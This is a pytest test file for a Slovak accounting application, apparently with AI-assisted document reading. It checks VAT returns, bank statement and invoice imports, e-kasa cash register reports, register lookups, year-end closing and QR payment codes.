import os, re, tempfile, pathlib, json
os.environ["DENNIK_DATA"] = tempfile.mkdtemp()
os.environ["DENNIK_AI_QUEUE"] = "off"          # čítanie dokladov na pozadí je v testoch vypnuté: testy čítajú cez /read?wait=1
os.environ["DENNIK_REGISTERS"] = "off"         # čítanie dokladov sa v testoch nepýta verejných registrov (sieť); test na to si ich zapne sám
from fastapi.testclient import TestClient
from app.main import app

ROOT = pathlib.Path(__file__).resolve().parent.parent


def client():
    c = TestClient(app)
    c.__enter__()
    return c


C = client()
CID = C.post("/api/v1/demo").json()["id"]
U = f"/api/v1/c/{CID}"


def test_double_entry_balances():
    tb = C.get(U + "/reports/trial-balance").json()
    assert abs(tb["check"]["sum_md"] - tb["check"]["sum_d"]) < 0.01
    uz = C.get(U + "/reports/statements").json()
    assert uz["diff"] == 0 and not uz["wrong_side"], uz
    assert uz["suvaha"]["r44"] > 0 and uz["suvaha"]["r37"] > 0      # úver rozdelený podľa splatnosti
    assert not uz["unknown_accounts"]


def test_vat_november():
    v = C.get(U + "/vat/2026-11").json()
    r = v["dph"]["rows"]
    assert r["r03"] == 10000 and r["r04"] == 2300          # tuzemsko 23 %
    assert r["r01a"] == 200 and r["r02a"] == 10            # 5 %
    assert r["r07"] == 2000 and r["r08"] == 460            # nadobudnutie z IČŠ
    assert r["r09b"] == 500 and r["r10b"] == 115           # služba § 69 ods. 3
    assert r["r17"] == 2300 + 10 + 460 + 115
    # odpočet: nájom 276 + operátor 18.40 + blok 13.80 + lízing 103.50 + samozdanenie 575
    assert r["r19"] == round(276 + 18.4 + 13.8 + 103.5 + 575, 2)
    assert r["r21"] == round(276 + 18.4 + 13.8 + 103.5, 2)
    assert r["r32"] == round(r["r17"] - r["r19"], 2) and r["r33"] == 0
    assert v["dph"]["payment"]["splatnost"] == "2026-12-28"   # 25. 12. je sviatok, 26.-27. víkend
    assert v["dph"]["payment"]["vs"] == "1100112026"
    kv = v["kv"]["sections"]
    assert len(kv["A1"]) == 1 and len(kv["B1"]) == 2 and len(kv["B2"]) == 3 and len(kv["B3"]) == 1
    assert v["kv"]["d2_total"]["zzn"] == 200
    assert v["sv"]["records"] == [{"stat": "AT", "id": "U99000020", "kod": "2", "hodnota": 3000}]
    assert v["oss"]["rows"] == [{"country": "DE", "rate": 19.0, "base": 1000.0, "vat": 190.0}]
    for form, per in (("dph", "2026-11"), ("kv", "2026-11"), ("sv", "2026-11"), ("oss", "2026-Q4")):
        x = C.get(U + f"/vat/{per}/{form}.xml")
        assert x.status_code == 200
        import xml.etree.ElementTree as ET
        ET.fromstring(x.content)


def test_schedules_and_bank():
    s = C.get(U + "/schedules?as_of=2026-11-30").json()
    loan = next(x for x in s["rows"] if x["kind"] == "loan")
    tb = {r["account"]: r for r in C.get(U + "/reports/trial-balance").json()["rows"]}
    remaining = round(loan["do_1r"] + loan["od_1_do_5r"] + loan["nad_5r"], 2)
    assert loan["buduce_uroky"] > 0                         # budúce úroky nie sú v účtovníctve
    assert abs(tb["381"]["ks"] - (3000 - 6 * 3000 / 36 + 1200 - 5 * 100)) < 0.02
    docs = C.get(U + "/documents?kind=BV&status=proposed").json()
    assert len(docs) == 1 and "nespárované: 1" in docs[0]["ai_note"]
    # výpis s nespárovaným riadkom čaká na schválenie celý: ani spárovaná splátka úveru ešte nie je v knihách
    bv = C.get(U + f"/documents/{docs[0]['id']}").json()
    assert bv["entries"] and all(e["status"] == "draft" for e in bv["entries"])
    assert abs(-tb["461"]["ks"] - remaining) > 1
    assert "nevyjasnené platby" in C.post(U + f"/documents/{bv['id']}/post").json()["needs_confirm"]
    assert C.post(U + f"/documents/{bv['id']}/post", json={"force": True}).json()["status"] == "posted"
    tb = {r["account"]: r for r in C.get(U + "/reports/trial-balance").json()["rows"]}
    assert abs(-tb["461"]["ks"] - remaining) < 0.01        # 461 = nesplatená istina podľa kalendára
    open_ = C.get(U + "/reports/open-items").json()
    assert not [o for o in open_ if o["ref"] in ("2026011", "2026110045", "308711")]
    C.post(U + f"/documents/{bv['id']}/unpost")
    # ten istý výpis druhýkrát: odmietne sa a nič nezapíše (predtým nový BV a 221/461 znova o 703,19)
    n = len(C.get(U + "/documents?status=").json())
    r = C.post(U + "/inbox?filename=vypis.xml", content=(ROOT / "sample" / "vypis_camt053_2026-11.xml").read_bytes())
    assert r.status_code == 400 and bv["number"] in r.json()["detail"] and len(C.get(U + "/documents?status=").json()) == n


def test_peppol_inbox_proposal_and_approval():
    data = (ROOT / "sample" / "peppol_faktura_prijata.xml").read_bytes()
    d = C.post(U + "/inbox?filename=faktura.xml", content=data).json()
    assert d["kind"] == "FP" and d["status"] == "proposed" and d["partner"].startswith("Vzorový prenajímateľ")
    tdd = b'<pxs:TaxData xmlns:pxs="urn:peppol:schema:sk-taxdata:1.0" xmlns:cbc="urn:oasis:names:specification:ubl:schema:xsd:CommonBasicComponents-2"><cbc:ID>1</cbc:ID></pxs:TaxData>'
    r = C.post(U + "/inbox?filename=TaxData.xml", content=tdd)             # TDD, ktorý Odoo prikladá k faktúre, nie je faktúra
    assert r.status_code == 400 and "TDD" in r.json()["detail"]
    again = C.post(U + "/inbox?filename=faktura.xml", content=data)        # tá istá faktúra druhýkrát, kým je prvá ešte návrh
    assert again.status_code == 400 and d["number"] in again.json()["detail"]
    base = [e for e in d["entries"] if e["vat_part"] == "Z"]
    assert {e["md"][:3] for e in base} == {"518", "502"} and all(e["status"] == "draft" for e in d["entries"])
    assert all(e["vat_code"] == "N23" for e in base) and d["ai_conf"] >= 0.5
    before = C.get(U + "/vat/2026-12").json()["dph"]["rows"]["r19"]
    assert C.post(U + f"/documents/{d['id']}/post").status_code == 200
    after = C.get(U + "/vat/2026-12").json()["dph"]["rows"]["r19"]
    assert round(after - before, 2) == 294.40
    fv = C.get(U + "/documents?kind=FV").json()[0]
    x = C.get(U + f"/documents/{fv['id']}/peppol.xml")
    from app import peppol
    back = peppol.parse(x.content)
    assert back["supplier"]["ic_dph"] == "SK2099999999" and back["total"] > 0


def test_draft_key_cannot_post():
    key = C.post("/api/v1/api-keys", json={"name": "ai", "role": "draft"}).json()["key"]
    h = {"x-api-key": key}
    d = C.post(U + "/documents", headers=h, json={"kind": "FP", "partner": "Nový dodávateľ", "date_issue": "2026-12-05",
                                                 "ext_number": "X1", "post": True,
                                                 "lines": [{"account": "518", "base": 100, "vat_code": "N23"}]}).json()
    assert d["status"] == "proposed" and all(e["status"] == "draft" for e in d["entries"])
    assert C.post(U + f"/documents/{d['id']}/post", headers=h).status_code == 403


def test_dppo_and_interim():
    t = C.post(U + "/reports/dppo", json={}).json()
    assert t["r200"] == 369 and t["r550"] in (10, 21, 24) and t["r1050"] >= t["r810"]
    assert t["r400"] == round(t["r100"] + 369, 2)
    i = C.get(U + "/reports/interim?as_of=2026-11-30").json()
    assert i["known_future_costs"] > 0 and "Odhad dane" in i["mail"]


# ---------------------------------------------------------------- 2. kolo: denná práca
def _ekasa_xlsx():
    import io, datetime as dt
    from openpyxl import Workbook
    wb = Workbook(); ws = wb.active; ws.title = "Obraty"
    ws.append([None])
    head = ["Obdobie od", "Obdobie do", "Počet dokladov", "Celková suma obratov"]
    vals = [dt.datetime(2026, 12, 1), dt.datetime(2026, 12, 31), 120, 1500.00]
    for rate, b, t in ((0, 0, 0), (5, 200, 10), (10, 0, 0), (19, 500, 95), (20, 0, 0), (23, 500, 115)):
        head += [f"Celková suma základov dane ({rate} %)", f"Celková suma dane ({rate} %)"]; vals += [b, t]
    ws.append(head); ws.append(vals)
    f = wb.create_sheet("Filtrovacie kritériá"); f.append(["Vystavil", "2099999999"])
    buf = io.BytesIO(); wb.save(buf); return buf.getvalue()


def test_vs_digits_and_who_posted():
    h = {"x-user": "Karol%20%C5%A0"}
    d = C.post(U + "/documents", headers=h, json={"kind": "FP", "partner": "Sample Software Ltd", "date_issue": "2026-12-06",
                                                 "ext_number": "INV-7790", "lines": [{"account": "518", "base": 50, "vat_code": "NEUS23"}]}).json()
    assert d["vs"] == "7790" and d["ext_number"] == "INV-7790" and d["status"] == "proposed"
    C.post(U + f"/documents/{d['id']}/post", headers={"x-user": "Zora"})
    rows = C.get(U + f"/journal?doc_id={d['id']}").json()
    assert rows[0]["created_by"] == "Karol Š" and rows[0]["posted_by"] == "Zora" and rows[0]["posted_at"]


def test_ekasa_import_kv_d1_and_bulk_post():
    r = C.post(U + "/inbox?filename=report_sumarnych_obratov.xlsx", content=_ekasa_xlsx()).json()
    assert r["kind"] == "EK" and r["status"] == "proposed" and r["total"] == 1500
    amounts = sorted(e["amount"] for e in r["entries"])
    assert amounts == [10, 80, 95, 115, 200, 500, 500]          # 80 = obrat mimo základov dane -> 379.999
    e80 = next(e for e in r["entries"] if e["amount"] == 80)
    assert e80["d"] == "379.999" and e80["ref"].startswith(r["number"] + "/") and e80["unclear"] and "379.999" in r["ai_note"]
    assert C.post(U + "/inbox?filename=report_sumarnych_obratov.xlsx", content=_ekasa_xlsx()).status_code == 400   # duplicita
    C.patch(U + f"/entries/{e80['id']}", json={"d": "324"})    # napr. prijaté zálohy za obaly
    res = C.post(U + "/documents-bulk/post", json={"ids": [r["id"]]}).json()
    assert len(res["posted"]) == 1
    v = C.get(U + "/vat/2026-12").json()
    assert v["kv"]["d1_total"] == {"z": 500.0, "d": 115.0, "zzn": 700.0, "dzn": 105.0, "suma_obratov": 1500.0}
    x = C.get(U + "/vat/2026-12/kv.xml").text
    assert '<D1 SumaObratov="1500" Z="500" D="115" ZZn="700" DZn="105" />' in x
    rows = v["dph"]["rows"]
    assert rows["r01"] >= 500 and rows["r01a"] >= 200


def test_close_month_posts_schedules_and_unclear_rows():
    r = C.post(U + "/close-month?period=2026-12").json()
    assert r["schedule_documents"] >= 3          # úver, lízing a poistenie za december
    wait = [x for x in C.get(U + "/unclear").json()["rows"] if x["doc_kind"] == "BV"]      # novembrový výpis: riadky bez dokladu sú zaúčtované a čakajú na vyjasnenie
    assert wait and all(x["status"] == "posted" and x["ref"].startswith(x["doc_number"] + "/") for x in wait), (wait, r["skipped"])


def test_saldo_split_sepa_and_xlsx():
    items = C.get(U + "/reports/open-items").json()
    pay = [i for i in items if i["side"] == "P" and i["balance"] < 0]
    assert pay and all(i["side"] in ("R", "P") for i in items)
    x = C.post(U + "/export/sepa.xml", json={"date": "2026-12-15", "items": [
        {"account": i["account"], "partner_id": i["partner_id"], "ref": i["ref"]} for i in pay]})
    assert x.status_code == 200
    import xml.etree.ElementTree as ET
    root = ET.fromstring(x.content)
    ns = {"p": "urn:iso:std:iso:20022:tech:xsd:pain.001.001.09"}
    tx = root.findall(".//p:CdtTrfTxInf", ns)
    total = sum(float(t.find("p:Amt/p:InstdAmt", ns).text) for t in tx)
    assert root.find(".//p:GrpHdr/p:NbOfTxs", ns).text == str(len(tx)) and abs(float(root.find(".//p:GrpHdr/p:CtrlSum", ns).text) - total) < 0.005
    import re
    assert all(re.fullmatch(r"/VS\d{10}/SS\d{10}/KS\d{4}", t.find("p:PmtId/p:EndToEndId", ns).text) for t in tx)
    assert root.find(".//p:DbtrAgt//p:BICFI", ns).text == "TATRSKBX"
    assert len(tx) < len(pay) or not x.headers.get("x-skipped")          # partner bez IBAN-u sa vynechá a ohlási
    from openpyxl import load_workbook
    import io
    wb = load_workbook(io.BytesIO(C.get(U + "/export/saldo.xlsx?side=R").content))
    assert wb.active.title == "Pohľadávky" and wb.active.max_row >= 4


def test_partner_update_resets_vies():
    p = C.get(U + "/lookups").json()["partners"][0]
    from app import db
    db.run("UPDATE partners SET vies_valid=1, vies_checked='2026-12-01' WHERE id=?", (p["id"],)); db.commit()
    q = C.patch(U + f"/partners/{p['id']}", json={"ic_dph": "SK2099000011", "bic": "TATRSKBX"}).json()
    assert q["vies_valid"] is None and q["bic"] == "TATRSKBX"
    from app import registers
    assert registers.vies("123")["valid"] is None and registers.rpo("12")["error"]


def test_partner_by_ico_fills_dic_from_ruz_and_ic_dph_confirmed_by_vies(monkeypatch):
    """Načítať z registra: sídlo z RPO, DIČ z Registra účtovných závierok, IČ DPH = SK + DIČ len keď ho potvrdí VIES.
    Každý zdroj môže zlyhať bez toho, aby zhodil ostatné."""
    from app import registers
    import urllib.error
    state = {"rpo": True, "ruz": True, "vies": "VALID"}

    def fake(url, timeout=20):
        if "statistics.sk" in url:
            if not state["rpo"]:
                raise urllib.error.URLError("down")
            return {"results": [{"fullNames": [{"value": "Skúšobná, s. r. o."}], "legalForms": [{"value": {"value": "Spoločnosť s ručením obmedzeným"}}],
                                 "addresses": [{"street": "Hlavná", "buildingNumber": "5", "postalCodes": ["811 01"], "municipality": {"value": "Bratislava"}}]}]}
        if "uctovne-jednotky" in url:
            assert "ico=12345678" in url
            if state["ruz"] is None:
                raise urllib.error.URLError("down")
            return {"id": [7, 9] if state["ruz"] else [], "existujeDalsieId": False}
        if "uctovna-jednotka?id=7" in url:
            return {"id": 7, "ico": "12345678", "dic": "2020999999", "nazovUJ": "Stará", "datumZrusenia": "2020-01-01", "datumPoslednejUpravy": "2026-01-01"}
        if "uctovna-jednotka?id=9" in url:
            return {"id": 9, "ico": "12345678", "dic": "2099123400", "nazovUJ": "Skúšobná, s. r. o.", "mesto": "Bratislava", "ulica": "Hlavná 5", "psc": "81101", "datumPoslednejUpravy": "2025-06-01"}
        if "vies" in url:
            assert url.endswith("/ms/SK/vat/2099123400")
            if state["vies"] is None:
                raise urllib.error.URLError("down")
            return {"isValid": state["vies"] == "VALID", "userError": state["vies"], "name": "Skúšobná, s. r. o.", "requestDate": "2026-12-24T10:00:00Z"}
        raise AssertionError(url)

    monkeypatch.setattr(registers, "_get", fake)
    r = C.get("/api/v1/lookup/ico/12 345 678").json()
    assert r["name"] == "Skúšobná, s. r. o." and r["city"] == "Bratislava" and r["zip"] == "81101"
    assert r["dic"] == "2099123400" and r["ic_dph"] == "SK2099123400" and r["vat"] == "valid" and r["notes"] == []
    assert r["sources"] == ["RPO ŠÚ SR", "Register účtovných závierok", "VIES"]
    state["vies"] = "INVALID"                      # neplatiteľ: DIČ áno, IČ DPH nie
    r = registers.by_ico("12345678")
    assert r["dic"] == "2099123400" and r["ic_dph"] is None and r["vat"] == "none" and "nepozná" in r["notes"][0]
    state["vies"] = None                           # VIES mlčí: IČ DPH sa neháda
    r = registers.by_ico("12345678")
    assert r["dic"] == "2099123400" and r["ic_dph"] is None and r["vat"] == "unknown" and "neodpovedal" in r["notes"][0]
    state.update(vies="VALID", ruz=False)          # živnostník: v RÚZ nie je, zvyšok z RPO ostáva
    r = registers.by_ico("12345678")
    assert r["name"] and r["dic"] is None and r["ic_dph"] is None and "doplň ručne" in r["notes"][0]
    state["ruz"] = None                            # RÚZ nedostupný
    r = registers.by_ico("12345678")
    assert r["name"] and r["dic"] is None and "nedostupný" in r["notes"][0]
    state.update(ruz=True, rpo=False)              # RPO nedostupné: názov a sídlo z RÚZ
    r = registers.by_ico("12345678")
    assert r["name"] == "Skúšobná, s. r. o." and r["street"] == "Hlavná 5" and r["country"] == "SK" and r["ic_dph"] == "SK2099123400"
    assert "nedostupný" in r["notes"][0] and r["sources"] == ["Register účtovných závierok", "VIES"]
    state["ruz"] = None                            # nič nedostupné: chyba ako doteraz
    assert registers.by_ico("12345678")["error"] and registers.by_ico("12")["error"]


def test_failed_write_rolls_back_and_does_not_lock():
    n = len(C.get(U + "/documents").json())
    r = C.post(U + "/entries", json={"date": "2026-12-07", "md": "999", "d": "221", "amount": 5, "text": "zlý účet"})
    assert r.status_code == 400
    assert len(C.get(U + "/documents").json()) == n            # doklad založený pred chybou sa vrátil späť
    ok = C.post(U + "/entries", json={"date": "2026-12-07", "md": "548", "d": "221", "amount": 5, "text": "v poriadku"})
    assert ok.status_code == 200


def _ekasa_detail_xlsx(register, rows):
    """rows: [(typ, suma, zaokr, {sadzba: (zaklad, dan)}, cislo_faktury)]"""
    import io, datetime as dt
    from openpyxl import Workbook
    wb = Workbook(); ws = wb.active; ws.title = "Doklady"
    head = ["Dátum zaevidovania v e-kasa", "Dátum vystavenia dokladu", "Dátum vytvorenia dokladu", "Unikátny identifikátor dokladu",
            "Overovací kód podnikateľa", "Typ dokladu", "Poradové číslo dokladu", "Číslo faktúry", "Číslo paragonu", "Suma dokladu", "Suma zaokrúhlenia"]
    rates = (0, 5, 10, 19, 20, 23)
    for r in rates:
        head += [f"Celková suma základov dane ({r} %)", f"Celková suma dane ({r} %)"]
    ws.append(head)
    for n, (typ, suma, zaokr, vat, inv) in enumerate(rows, 1):
        d = dt.datetime(2027, 1, 15, 10, n)
        line = [d, d, d, f"O-{n}", "x", typ, n, inv, None, suma, zaokr]
        for r in rates:
            line += list(vat.get(r, (0, 0)))
        ws.append(line)
    wb.create_sheet("Položky dokladu").append(["Unikátny identifikátor dokladu"])
    f = wb.create_sheet("Filtrovacie kritériá")
    for k, v in (("Kód pokladnice", register), ("Dátum od", dt.datetime(2027, 1, 1)), ("Dátum do", dt.datetime(2027, 1, 31, 23, 59, 59)), ("Vystavil", "2099999999")):
        f.append([k, v])
    buf = io.BytesIO(); wb.save(buf); return buf.getvalue()


def test_ekasa_detail_registers_invoice_pairing_and_card():
    C.post(U + "/documents", json={"kind": "FV", "partner": "Vzorový odberateľ, a. s.", "ext_number": "270100001", "date_issue": "2027-01-05",
                                   "post": True, "lines": [{"account": "602", "base": 100, "vat_code": "V23"}]})
    r1 = [("Pokladničný doklad", 12.30, 0, {23: (10, 2.30)}, None), ("Pokladničný doklad", 10.50, 0.02, {5: (9.98, 0.50)}, None),
          ("Vklad", 50, 0, {}, None), ("Výber", 60, 0, {}, None)]
    r2_ = [("Pokladničný doklad", 5.95, 0, {19: (5, 0.95)}, None)]
    vrp = [("Úhrada faktúry", 123, 0, {}, "270100001")]
    d = C.post(U + "/inbox?filename=report_evidovanych_dokladov_1.xlsx", content=_ekasa_detail_xlsx("88820999999990001", r1)).json()
    assert d["kind"] == "EK" and d["total"] == 22.80
    C.post(U + "/inbox?filename=report_evidovanych_dokladov_2.xlsx", content=_ekasa_detail_xlsx("88820999999990002", r2_))
    d2 = C.post(U + "/inbox?filename=report_evidovanych_dokladov_v.xlsx", content=_ekasa_detail_xlsx("99920999999990001", vrp)).json()
    assert d2["id"] == d["id"] and d2["total"] == round(22.80 + 5.95 + 123, 2)          # jeden doklad za mesiac
    e = d2["entries"]
    assert {x["md"] for x in e if x["d"] == "602"} == {"211.001", "211.002"}
    pay = next(x for x in e if x["d"] == "311")
    assert pay["md"] == "211.901" and pay["ref"] == "270100001" and pay["partner"].startswith("Vzorový odberateľ")
    assert any(x["d"] == "648" and x["amount"] == 0.02 for x in e)
    assert any(x["md"] == "261" and x["amount"] == 60 for x in e) and any(x["d"] == "261" and x["amount"] == 50 for x in e)
    assert "platby kartou" in d2["ai_note"]
    d3 = C.post(U + f"/documents/{d['id']}/ekasa-card", json={"88820999999990001": 12.30}).json()
    card = next(x for x in d3["entries"] if x["md"] == "315.199")
    assert card["d"] == "211.001" and card["amount"] == 12.30 and "platby kartou" not in d3["ai_note"]
    d4 = C.post(U + f"/documents/{d['id']}/ekasa-card", json={"88820999999990001": 12.30, "_from": "261"}).json()
    assert next(x for x in d4["entries"] if x["md"] == "315.199")["d"] == "261"
    assert C.post(U + f"/documents/{d['id']}/post").status_code == 200
    assert not [o for o in C.get(U + "/reports/open-items").json() if o["ref"] == "270100001"]      # faktúra je uhradená
    k = C.get(U + "/vat/2027-01").json()["kv"]["d1_total"]
    assert k == {"z": 10.0, "d": 2.3, "zzn": 14.98, "dzn": 1.45, "suma_obratov": 151.75}


def test_journal_tail_hk_and_year_close():
    cid = C.post("/api/v1/companies", json={"name": "Uzávierka test s. r. o.", "vat_payer": 0, "year": 2031}).json()["id"]
    V = f"/api/v1/c/{cid}"
    ent = lambda date, md, d, amount, **k: C.post(V + "/entries", json={"date": date, "md": md, "d": d, "amount": amount, "text": "t", **k})
    assert ent("2031-01-01", "221", "701", 5000, kind="PS").status_code == 200
    ent("2031-01-01", "701", "411", 5000, kind="PS")
    for m in range(1, 11):
        ent(f"2031-{m:02d}-15", "221", "602", 100 * m)
    ent("2031-06-30", "518", "321.001", 1200)
    ent("2031-12-31", "591", "341", 430)
    # denník: posledné riadky + súčty celého filtra v hlavičkách
    r = C.get(V + "/journal?date_from=2031-01-01&tail=3")
    assert [x["date"] for x in r.json()] == ["2031-09-15", "2031-10-15", "2031-12-31"]
    assert r.headers["x-total-count"] == "14" and float(r.headers["x-total-amount"]) == 10000 + 5500 + 1200 + 430
    # hlavná kniha: stav k dátumu, počiatočný stav v detaile účtu, T-účty, export
    tb = {x["account"]: x for x in C.get(V + "/reports/trial-balance?date_from=2031-01-01&date_to=2031-03-31").json()["rows"]}
    assert tb["221"]["ps"] == 5000 and tb["221"]["md"] == 600 and tb["221"]["ks"] == 5600
    a = C.get(V + "/reports/account/221?date_from=2031-04-01&date_to=2031-06-30").json()
    assert a["ps"] == 5600 and a["md"] == 1500 and a["ks"] == 7100 and len(a["rows"]) == 3 and a["rows"][-1]["running"] == 7100
    t = {x["account"]: x for x in C.get(V + "/reports/t-accounts?date_from=2031-01-01&date_to=2031-12-31&prefix=3").json()}
    assert set(t) == {"321.001", "341"} and t["321.001"]["d_rows"][0]["counter"] == "518" and t["321.001"]["ks"] == -1200
    x = C.get(V + "/export/account.xlsx?account=221&date_from=2031-01-01&date_to=2031-12-31")
    assert x.status_code == 200 and x.content[:2] == b"PK"
    # ročná uzávierka
    st = C.get(V + "/year-close").json()
    assert not st["closed"] and st["result"] == 5500 - 1200 - 430
    r = C.post(V + "/year-close").json()
    assert r["result"] == 3870
    uz = C.get(V + f"/journal?doc_id={r['uz_doc']}").json()
    side = lambda acct: round(sum(e["amount"] for e in uz if e["md"] == acct) - sum(e["amount"] for e in uz if e["d"] == acct), 2)
    assert side("710") == 0 and side("702") == 0                                   # uzávierkové účty sa vyrovnajú
    assert C.post(V + "/year-close").status_code == 400                            # druhýkrát nie
    tb = C.get(V + "/reports/trial-balance").json()                                # výkazy 2031 uzávierkové zápisy nevidia
    assert {x["account"]: x["ks"] for x in tb["rows"]}["602"] == -5500
    assert C.get(V + "/reports/statements").json()["diff"] == 0
    C.patch(V, json={"year": 2032})
    tb = {x["account"]: x for x in C.get(V + "/reports/trial-balance").json()["rows"]}
    assert tb["221"]["ps"] == 10500 and tb["221"]["md"] == 0 and tb["431"]["ps"] == -3870 and tb["411"]["ps"] == -5000
    assert "602" not in tb and "518" not in tb and abs(sum(x["ps"] for x in tb.values())) < 0.01
    assert C.get(V + "/reports/statements").json()["diff"] == 0
    C.patch(V, json={"year": 2031})
    assert C.delete(V + "/year-close").json()["deleted_documents"] == 2
    assert not C.get(V + "/year-close").json()["closed"]


def test_issued_invoice_advance_invoice_qr_pdf_peppol():
    import datetime as dt, lzma, struct, binascii
    from app import invoicing
    C.patch(U, json={"reg_text": "Zapísaná v OR MS Bratislava III, oddiel Sro, vložka č. 0/B (demo)"})
    lines = [{"text": "Návrh interiéru - etapa 1", "qty": 12, "unit": "hod", "price": 55.5, "vat_code": "V23", "account": "602"},
             {"text": "Odborná literatúra", "qty": 3, "unit": "ks", "price": 9.99, "vat_code": "V5", "account": "604"}]
    d = C.post(U + "/invoices", json={"kind": "FV", "partner": "Vzorový odberateľ, a. s.", "date_issue": "2026-12-10", "date_tax": "2026-12-09",
                                      "lines": lines, "note": "Ďakujeme za spoluprácu.", "post": True}).json()
    assert d["status"] == "posted" and d["ext_number"] == d["vs"] and d["ext_number"].startswith("2026") and d["date_due"] == "2026-12-24"
    inv = d["meta"]["invoice"]
    assert inv["base"] == 695.97 and inv["vat"] == round(153.18 + 1.50, 2) and d["total"] == 850.65
    e = d["entries"]
    assert round(sum(x["amount"] for x in e if x["md"] == "311"), 2) == 850.65
    assert {(x["d"], x["vat_code"], x["amount"]) for x in e if x["vat_part"] == "Z"} == {("602", "V23", 666.0), ("604", "V5", 29.97)}
    # QR: PAY by square sa dá rozbaliť späť a nesie sumu, VS, IBAN a splatnosť
    from app import db
    company = db.one("SELECT * FROM companies WHERE id=?", (CID,))
    code = invoicing.payment_qr(company, d)
    bits = "".join(f"{'0123456789ABCDEFGHIJKLMNOPQRSTUV'.index(ch):05b}" for ch in code)
    raw = bytes(int(bits[i:i + 8], 2) for i in range(0, len(bits) - len(bits) % 8, 8))
    size = struct.unpack("<H", raw[2:4])[0]
    body = lzma.LZMADecompressor(lzma.FORMAT_RAW, filters=[{"id": lzma.FILTER_LZMA1, "lc": 3, "lp": 0, "pb": 2, "dict_size": 131072}]).decompress(raw[4:], size)
    f = body[4:].decode().split("\t")
    assert struct.unpack("<I", body[:4])[0] == binascii.crc32(body[4:])
    assert f[3] == "850.65" and f[4] == "EUR" and f[5] == "20261224" and f[6] == d["vs"] and f[12] == company["iban"] and f[13] == "TATRSKBX"
    import io, re
    import xml.etree.ElementTree as ET
    from pypdf import PdfReader
    # logo PAY by square je povinné pri každom kóde: na obrazovke nezmenené tvary zo súboru, v PDF farba a rozmery z logo manuálu
    svg = C.get(U + f"/documents/{d['id']}/qr.svg").text
    logo = [re.findall(r'<path fill="(#\w+)" d="([^"]+)"', invoicing.PAY_LOGO[k].read_text(encoding="utf-8")) for k in ("screen", "print")]
    assert ET.fromstring(svg).tag == "{http://www.w3.org/2000/svg}svg" and all(f'fill="{c}" d="{p}"' in svg for c, p in logo[0]) and len(logo[0]) == 15 and len(logo[1]) == 17
    content = PdfReader(io.BytesIO(C.get(U + f"/documents/{d['id']}/invoice.pdf").content)).pages[0].get_contents().get_data().decode("latin-1")
    assert "0.4353 0.6431 0.8431 rg" in content and abs(invoicing.LOGO_H / invoicing.LOGO_W - 172.257813 / 146.992188) < 0.0001
    pdf = C.get(U + f"/documents/{d['id']}/invoice.pdf")
    assert pdf.status_code == 200 and pdf.content[:5] == b"%PDF-" and len(pdf.content) > 20000
    x = C.get(U + f"/documents/{d['id']}/peppol.xml").text
    assert '<cbc:InvoicedQuantity unitCode="HUR">12</cbc:InvoicedQuantity>' in x and ">850.65</cbc:PayableAmount>" in x and ">55.50</cbc:PriceAmount>" in x
    assert C.put(U + f"/invoices/{d['id']}", json={"kind": "FV", "partner_id": d["partner_id"], "lines": lines}).status_code == 400   # zaúčtovaná
    # zálohová faktúra: neúčtuje sa, má vlastný číselný rad, platba z výpisu ide na 324
    z = C.post(U + "/invoices", json={"kind": "ZV", "partner_id": d["partner_id"], "date_issue": "2026-12-11",
                                      "lines": [{"text": "Záloha na etapu 2", "qty": 1, "price": 1000, "vat_code": "V23"}], "post": True}).json()
    assert z["status"] == "posted" and not z["entries"] and z["total"] == 1230 and z["vs"] != d["vs"] and z["vs"][4] == "9" and z["paid"] == 0
    assert b"%PDF-" == C.get(U + f"/documents/{z['id']}/invoice.pdf").content[:5]
    assert C.get(U + f"/documents/{z['id']}/peppol.xml").status_code == 400
    camt = f"""<?xml version="1.0"?><Document xmlns="urn:iso:std:iso:20022:tech:xsd:camt.053.001.02"><BkToCstmrStmt><Stmt><Id>ZV-1</Id>
      <Acct><Id><IBAN>{company['iban']}</IBAN></Id></Acct><Ntry><Amt Ccy="EUR">1230.00</Amt><CdtDbtInd>CRDT</CdtDbtInd><BookgDt><Dt>2026-12-14</Dt></BookgDt>
      <NtryDtls><TxDtls><Refs><EndToEndId>/VS{z['vs']}</EndToEndId></Refs><RltdPties><Dbtr><Nm>Vzorový odberateľ, a. s.</Nm></Dbtr></RltdPties>
      <RmtInf><Ustrd>zaloha</Ustrd></RmtInf></TxDtls></NtryDtls></Ntry></Stmt></BkToCstmrStmt></Document>"""
    r = C.post(U + "/inbox?filename=vypis_zv.xml", content=camt.encode()).json()
    bv = C.get(U + f"/documents/{r['doc_id']}").json()
    row = bv["entries"][0]
    assert (row["md"], row["d"], row["amount"], row["ref"]) == ("221", "324", 1230.0, z["vs"]) and row["partner_id"] == z["partner_id"]
    C.post(U + f"/documents/{bv['id']}/post")
    assert C.get(U + f"/documents/{z['id']}").json()["paid"] == 1230
    # kópia prijatej faktúry
    fp = next(x for x in C.get(U + "/documents?status=posted").json() if x["kind"] == "FP")
    k = C.post(U + f"/documents/{fp['id']}/copy").json()
    assert k["status"] == "proposed" and k["id"] != fp["id"] and len(k["entries"]) == len(C.get(U + f"/documents/{fp['id']}").json()["entries"])
    assert all(x["status"] == "draft" and x["date"] == dt.date.today().isoformat() for x in k["entries"])


def test_advance_payment_invoice_and_final_settlement():
    rows = lambda per: C.get(U + f"/vat/{per}").json()["dph"]["rows"]
    n0, d0 = rows("2026-11"), rows("2026-12")
    z = C.post(U + "/invoices", json={"kind": "ZV", "partner": "Vzorový odberateľ, a. s.", "date_issue": "2026-11-10",
                                      "lines": [{"text": "Záloha na projekt", "qty": 1, "unit": "projekt", "price": 1000, "vat_code": "V23"}], "post": True}).json()
    assert C.post(U + f"/documents/{z['id']}/advance-invoice").status_code == 400          # bez prijatej platby
    C.post(U + "/entries", json={"date": "2026-11-20", "md": "221", "d": "324", "amount": 1230, "text": "Úhrada zálohy", "partner_id": z["partner_id"], "ref": z["vs"]})
    dp = C.post(U + f"/documents/{z['id']}/advance-invoice").json()
    assert dp["kind"] == "FV" and dp["total"] == 1230 and dp["to_pay"] == 0 and dp["date_tax"] == "2026-11-20" and dp["status"] == "posted"
    assert [(e["md"], e["d"], e["amount"], e["vat_base"]) for e in dp["entries"]] == [("324", "343", 230.0, 1000.0)]
    n1 = rows("2026-11")
    assert round(n1["r03"] - n0["r03"], 2) == 1000 and round(n1["r04"] - n0["r04"], 2) == 230      # daň z prijatej platby v novembri
    assert C.post(U + f"/documents/{z['id']}/advance-invoice").status_code == 400          # druhá už nie
    x = C.get(U + f"/documents/{dp['id']}/peppol.xml").text
